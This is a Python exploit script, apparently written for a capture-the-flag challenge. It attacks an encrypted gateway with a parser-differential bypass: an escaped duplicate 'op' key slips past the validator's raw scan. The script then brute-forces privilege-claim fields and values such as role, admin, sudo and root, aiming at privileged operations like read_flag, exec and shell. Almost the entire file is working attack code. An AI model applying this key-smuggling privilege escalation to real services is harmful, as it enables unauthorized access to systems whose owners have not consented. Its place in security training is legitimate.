#!/usr/bin/env python3
"""Top-level privilege claims combined with non-guest parsed op (escaped-key bypass).

Prior sweeps tested top-level claims only with op=status, and privileged ops only with
args-level claims. Test the intersection.

NOTE: the escaped key must be a RAW single-backslash \\u006fp in the JSON text
(json.loads decodes the key to "op"; the validator's raw scan ignores it).
"""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

OPS = ["operator","operator_access","access","read","read_flag","read_file","archive","exec","shell",
       "operator_panel","operator_console","operator_only","breakglass","superuser"]
FIELDS = ["role","channel","access","scope","level","typ","type","as","privilege","admin",
          "operator","elevated","privileged","identity","principal","actor","sub","user","user_role",
          "session_type","auth","authz","clearance","access_level","privilege_level","channel_id",
          "operator_mode","sudo","root","internal"]
VALUES = ["operator","oa","admin",True]

def MK(op, args_json, extra_pairs):
    # extra_pairs: list of (key_json_text, value_json_text)
    parts = ['"op":"status"', '"\\u006fp":' + json.dumps(op), '"args":' + args_json]
    parts += [k + ':' + v for k, v in extra_pairs]
    return ('{' + ','.join(parts) + '}').encode()

def main():
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for op in OPS:
        for f in FIELDS:
            for v in VALUES:
                pt = MK(op, "{}", [(json.dumps(f), json.dumps(v))])
                assert b'"\\u006fp":' in pt and b'"op":"status"' in pt
                try:
                    st, body = call_raw(g, pt)
                except Exception as e:
                    print("EXC", op, f, repr(e)[:50], flush=True); time.sleep(1.2); continue
                n += 1
                if not (st == 400 and b"bad envelope" in body):
                    hits += 1
                    print("HIT", op, f, repr(v), "=>", st, body[:300], flush=True)
                time.sleep(0.38)
            if n % 100 < 60: print("progress", n, "hits", hits, flush=True)
        print("done op", op, "n", n, "hits", hits, flush=True)
    # nested claims containers with privileged op
    for op in ["operator","operator_access","access","read","read_flag","exec"]:
        for cont in ["claims","ctx","context","session","auth","meta","actor","subject","principal"]:
            for inner in [{"role":"operator"},{"channel":"oa"},{"access":"operator"},{"typ":"operator"},
                          {"role":"operator","channel":"oa","access":"oa","scope":"operator"},
                          {"admin":True},{"operator":True},{"privileged":True}]:
                pt = MK(op, "{}", [(json.dumps(cont), json.dumps(inner))])
                try: st, body = call_raw(g, pt)
                except Exception as e: time.sleep(1.2); continue
                n += 1
                if not (st == 400 and b"bad envelope" in body):
                    hits += 1; print("HIT-NEST", op, cont, inner, "=>", st, body[:300], flush=True)
                time.sleep(0.38)
        print("done nested op", op, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
